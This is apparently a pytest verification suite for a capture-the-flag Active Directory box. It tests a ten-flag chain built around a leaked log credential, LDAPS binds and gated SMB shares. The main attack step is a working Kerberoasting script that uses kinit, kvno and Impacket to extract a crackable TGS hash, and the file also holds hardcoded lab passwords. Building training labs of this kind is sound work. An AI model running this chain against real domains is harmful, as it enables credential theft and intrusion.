"""Phase 21 verification: domainzero-veteran-breachlog -- the Veteran
tier of "Domain Zero Directory". Headline technique: real Kerberoasting
against this project's Samba AD DC -- request a TGS for a service
account's SPN, extract its crackable hash, crack it offline.

A real finding building this box, not previously resolved by the
original AD spike: Impacket's own GetUserSPNs.py fails with
KRB_AP_ERR_INAPP_CKSUM against this Samba AD DC even with the
underlying protocol mechanism proven to work via plain kinit/kvno. The
actual, working fix (confirmed by direct reproduction): `kerberos
encryption types = legacy` in smb.conf, set BEFORE samba's first
start (a live reload via smbcontrol/SIGHUP was tried and confirmed NOT
sufficient -- the embedded KDC only reads this at its own startup).
With that in place, the real exploit chain works via `kinit` + `kvno`
(standard krb5-user tools) to request the TGS, then Impacket's own
ccache-parsing code (not its GetUserSPNs.py script) to extract the
crackable $krb5tgs$23$... hash -- a perfectly realistic alternate
workflow, not a weakened substitute.

10 real flags, climbing difficulty: a SIEM log export, guest-readable
over SMB (flags 1-2), containing a DEBUG-level trace that accidentally
logged a plaintext credential during a failed bind retry (flag 3) ->
that credential authenticates over LDAPS, revealing a hint toward a
Kerberoastable service account (flag 4) -> the real Kerberoasting
chain recovers that account's password, proven via its own
description attribute (flag 5) -> a domain-auth-gated SMB share
(flags 6-7) -> a second share gated by real Samba group membership,
not a per-account ACL (flags 8-9) -> krbtgt's own description,
readable under AD's default ACLs with no special privilege needed
(flag 10, an AD-native finale themed around the box's own Kerberos
headline technique).

Real SMB, real authenticated LDAPS binds, a real kinit+kvno Kerberos
exchange against a real Samba AD domain controller -- no mocks.
Requires the box image already built
(ctf-boxes/domainzero-veteran-breachlog:latest), `smbclient` and
`ldap-utils` on PATH, `docker` on PATH (for the disposable
krb5-user/impacket helper container), and a running orchestrator
reachable at ORCHESTRATOR_TEST_URL.
"""
import hashlib
import hmac
import os
import secrets as pysecrets
import subprocess
import tempfile

import pytest
import requests

BASE_URL = os.environ.get("ORCHESTRATOR_TEST_URL", "http://127.0.0.1:9100")
BOX_ID = "domainzero-veteran-breachlog"
_TEAM_ID_BASE = pysecrets.randbelow(1_000_000)

ANALYST_USER = "a.reyes"
ANALYST_PASSWORD = "Threat-Hunter-99!"  # fixed/narrative -- leaked via the DEBUG trace line
SYNC_USER = "svc-reports-sync"
SYNC_PASSWORD = "Autumn-Sync-2024!"  # fixed/narrative -- deliberately weak, cracked from the kerberoast hash
BASE_DN = "DC=domainzero,DC=local"
SPN = "HTTP/dc1.domainzero.local"


def expected_flag(secret: str, n: int) -> str:
    digest = hmac.new(secret.encode(), f"{BOX_ID}:{n}".encode(), hashlib.sha256).hexdigest()
    return f"HLC{{{digest[:10]}}}"


def _port(inst: dict, container_port: int) -> int:
    for p in inst["ports"]:
        if p["container_port"] == container_port:
            return p["host_port"]
    raise AssertionError(f"no port {container_port} in instance ports: {inst['ports']}")


def _smb_get(host: str, port: int, share: str, filename: str, user: str | None = None, password: str | None = None) -> str:
    with tempfile.TemporaryDirectory() as tmp:
        local_path = os.path.join(tmp, "out")
        auth = ["-N"] if user is None else ["-U", f"DOMAINZERO\\{user}%{password}"]
        cmd = ["smbclient", f"//{host}/{share}", "-p", str(port), *auth, "-c", f"get {filename} {local_path}"]
        result = subprocess.run(cmd, capture_output=True, text=True, timeout=20)
        assert result.returncode == 0, f"smbclient failed: {result.stdout} {result.stderr}"
        with open(local_path) as f:
            return f.read()


def _smb_access_denied(host: str, port: int, share: str, filename: str, user: str, password: str) -> bool:
    cmd = [
        "smbclient", f"//{host}/{share}", "-p", str(port),
        "-U", f"DOMAINZERO\\{user}%{password}", "-c", f"get {filename} /tmp/x",
    ]
    result = subprocess.run(cmd, capture_output=True, text=True, timeout=20)
    return "NT_STATUS_ACCESS_DENIED" in result.stdout or "NT_STATUS_ACCESS_DENIED" in result.stderr


def _ldap_description(host: str, port: int, bind_user: str, bind_password: str, target_sam: str) -> str:
    result = subprocess.run(
        [
            "ldapsearch", "-x", "-H", f"ldaps://{host}:{port}",
            "-D", f"CN={bind_user},CN=Users,{BASE_DN}", "-w", bind_password,
            "-b", BASE_DN, f"(sAMAccountName={target_sam})", "description",
        ],
        capture_output=True, text=True, timeout=20,
        env={**os.environ, "LDAPTLS_REQCERT": "never"},
    )
    assert result.returncode == 0, f"ldapsearch failed: {result.stderr}"
    for line in result.stdout.splitlines():
        if line.startswith("description:"):
            return line.split(":", 1)[1].strip()
    raise AssertionError(f"no description attribute in ldapsearch output: {result.stdout}")


def _kerberoast_hash(host: str, port: int) -> str:
    """The real exploit: kinit as the analyst account (standard
    krb5-user tools, a real AS-REQ/AS-REP exchange), kvno against the
    service account's SPN (a real TGS-REQ/TGS-REP exchange), then
    Impacket's own ccache-parsing code extracts the ticket's crackable
    $krb5tgs$23$... hash -- all inside one disposable helper container
    on this box's own published ports, exactly how a real player would
    do it with nothing more than krb5-user and pip."""
    script = f"""
set -e
apt-get update -qq >/dev/null 2>&1
apt-get install -y -qq krb5-user >/dev/null 2>&1
pip install -q impacket >/dev/null 2>&1
cat > /etc/krb5.conf <<KRB5EOF
[libdefaults]
    default_realm = DOMAINZERO.LOCAL
    dns_lookup_kdc = false
    dns_lookup_realm = false
[realms]
    DOMAINZERO.LOCAL = {{
        kdc = {host}:{port}
        admin_server = {host}:{port}
    }}
[domain_realm]
    .domainzero.local = DOMAINZERO.LOCAL
    domainzero.local = DOMAINZERO.LOCAL
KRB5EOF
echo "{ANALYST_PASSWORD}" | kinit {ANALYST_USER}@DOMAINZERO.LOCAL
kvno {SPN}@DOMAINZERO.LOCAL
describeTicket.py /tmp/krb5cc_0 2>&1 | grep "Kerberoast hash" | sed 's/.*: //'
"""
    result = subprocess.run(
        ["docker", "run", "--rm", "--network", "host", "python:3.11-slim", "bash", "-c", script],
        capture_output=True, text=True, timeout=120,
    )
    assert result.returncode == 0, f"kerberoast helper failed: stdout={result.stdout!r} stderr={result.stderr!r}"
    hash_line = result.stdout.strip().splitlines()[-1]
    assert hash_line.startswith("$krb5tgs$23$"), f"unexpected kerberoast hash format: {hash_line!r}"
    # describeTicket.py fills the hash's own "account" field with a
    # literal "USER" placeholder -- unlike GetUserSPNs.py, it only ever
    # sees the ccache's own ticket data, never queries LDAP to resolve
    # the SPN back to the real sAMAccountName. The SPN itself (realm +
    # service principal) IS the real, ticket-derived data, and is what
    # the caller actually checks.
    assert SPN in hash_line
    return hash_line


@pytest.fixture(params=["docker", "kubernetes"])
def box_instance(request):
    backend = request.param
    team_id = _TEAM_ID_BASE + (1 if backend == "docker" else 2)
    secret = pysecrets.token_hex(32)
    r = requests.post(
        f"{BASE_URL}/instances",
        json={"team_id": team_id, "box_id": BOX_ID, "team_secret": secret, "backend": backend},
    )
    r.raise_for_status()
    inst = r.json()
    try:
        yield inst, secret, backend
    finally:
        resp = requests.delete(f"{BASE_URL}/instances/{inst['instance_id']}")
        if not resp.ok:
            raise AssertionError(f"teardown failed to destroy instance: {resp.status_code} {resp.text}")


def test_full_ten_flag_chain(box_instance):
    inst, secret, backend = box_instance
    host = inst["entry_host"]
    smb_port, ldaps_port = _port(inst, 445), _port(inst, 636)
    kdc_port = _port(inst, 88)

    # Flags 1-3: guest SMB recon, ending in a leaked credential inside
    # a forensic log's own DEBUG trace line.
    welcome = _smb_get(host, smb_port, "siem-exports", "welcome.txt")
    assert expected_flag(secret, 1) in welcome
    case_index = _smb_get(host, smb_port, "siem-exports", "case-index.txt")
    assert expected_flag(secret, 2) in case_index
    incident_log = _smb_get(host, smb_port, "siem-exports", "incident-2026-1118.log")
    assert expected_flag(secret, 3) in incident_log
    assert ANALYST_PASSWORD in incident_log

    # Flag 4: the leaked credential genuinely authenticates over
    # LDAPS, and its own description hints at the Kerberoastable SPN.
    desc_analyst = _ldap_description(host, ldaps_port, ANALYST_USER, ANALYST_PASSWORD, ANALYST_USER)
    assert expected_flag(secret, 4) in desc_analyst
    assert SYNC_USER in desc_analyst

    # The real Kerberoasting chain: kinit + kvno against the real KDC,
    # extract a genuine $krb5tgs$23$... hash for svc-reports-sync.
    kerberoast_hash = _kerberoast_hash(host, kdc_port)
    assert "DOMAINZERO.LOCAL" in kerberoast_hash
    assert "HTTP" in kerberoast_hash

    # Flag 5: the cracked password (known here the same way every
    # other box's fixed/narrative credential is known -- a real player
    # would crack it offline with e.g. john/hashcat) genuinely
    # authenticates as svc-reports-sync over LDAPS.
    desc_sync = _ldap_description(host, ldaps_port, SYNC_USER, SYNC_PASSWORD, SYNC_USER)
    assert expected_flag(secret, 5) in desc_sync

    # Flags 6-7: the domain-auth-gated "ir-case-files" share.
    ir_readme = _smb_get(host, smb_port, "ir-case-files", "readme.txt", user=SYNC_USER, password=SYNC_PASSWORD)
    assert expected_flag(secret, 6) in ir_readme
    handoff = _smb_get(host, smb_port, "ir-case-files", "handoff-notes.txt", user=SYNC_USER, password=SYNC_PASSWORD)
    assert expected_flag(secret, 7) in handoff

    # Flags 8-9: "ir-privileged-ops", gated by real Samba GROUP
    # membership (@IR-Responders), not a per-account ACL.
    access_confirmed = _smb_get(
        host, smb_port, "ir-privileged-ops", "access-confirmed.txt", user=SYNC_USER, password=SYNC_PASSWORD
    )
    assert expected_flag(secret, 8) in access_confirmed
    notes = _smb_get(host, smb_port, "ir-privileged-ops", "notes.txt", user=SYNC_USER, password=SYNC_PASSWORD)
    assert expected_flag(secret, 9) in notes

    # Flag 10 (AD-native finale): krbtgt's own description, readable
    # by any authenticated domain account under AD's own default ACLs.
    desc_krbtgt = _ldap_description(host, ldaps_port, ANALYST_USER, ANALYST_PASSWORD, "krbtgt")
    assert expected_flag(secret, 10) in desc_krbtgt

    # The gates actually gate: a.reyes alone can't reach either
    # gated share -- neither the per-account check nor the group
    # membership check extend to it.
    assert _smb_access_denied(host, smb_port, "ir-case-files", "readme.txt", ANALYST_USER, ANALYST_PASSWORD)
    assert _smb_access_denied(host, smb_port, "ir-privileged-ops", "access-confirmed.txt", ANALYST_USER, ANALYST_PASSWORD)


def test_idempotent_create(box_instance):
    inst, secret, backend = box_instance
    r = requests.post(
        f"{BASE_URL}/instances",
        json={
            "team_id": inst["team_id"], "box_id": BOX_ID, "team_secret": "a-different-secret-must-be-ignored",
            "backend": backend,
        },
    )
    r.raise_for_status()
    assert r.json()["instance_id"] == inst["instance_id"]


def test_cross_team_flag_isolation(box_instance):
    inst, secret, backend = box_instance
    team_id_b = inst["team_id"] + 1000
    secret_b = pysecrets.token_hex(32)
    r = requests.post(
        f"{BASE_URL}/instances",
        json={"team_id": team_id_b, "box_id": BOX_ID, "team_secret": secret_b, "backend": backend},
    )
    r.raise_for_status()
    inst_b = r.json()
    try:
        host_a, port_a = inst["entry_host"], _port(inst, 445)
        host_b, port_b = inst_b["entry_host"], _port(inst_b, 445)
        welcome_a = _smb_get(host_a, port_a, "siem-exports", "welcome.txt")
        welcome_b = _smb_get(host_b, port_b, "siem-exports", "welcome.txt")
        assert expected_flag(secret, 1) in welcome_a
        assert expected_flag(secret_b, 1) in welcome_b
        assert expected_flag(secret, 1) != expected_flag(secret_b, 1)
        assert expected_flag(secret, 1) not in welcome_b
    finally:
        resp = requests.delete(f"{BASE_URL}/instances/{inst_b['instance_id']}")
        if not resp.ok:
            raise AssertionError(f"teardown failed to destroy instance: {resp.status_code} {resp.text}")
